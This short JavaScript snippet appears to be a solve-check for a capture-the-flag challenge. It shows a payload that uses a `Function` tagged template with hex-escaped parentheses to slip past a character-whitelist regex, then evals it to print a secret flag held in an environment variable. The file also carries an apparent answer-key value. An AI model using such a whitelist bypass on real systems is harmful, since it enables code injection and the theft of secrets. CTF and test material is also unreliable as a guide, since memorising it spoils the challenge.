const p = "Function`console.log\\x28process.env.FLAG\\x29```";
console.log(p, /^[.0-9A-z]+$/.test(p));
process.env.FLAG = "⟦answer:alpacahack-march-2026-timed-solve-2026-11-26/files/dot-chain/dot-chain-check.js#1⟧";
eval(p);
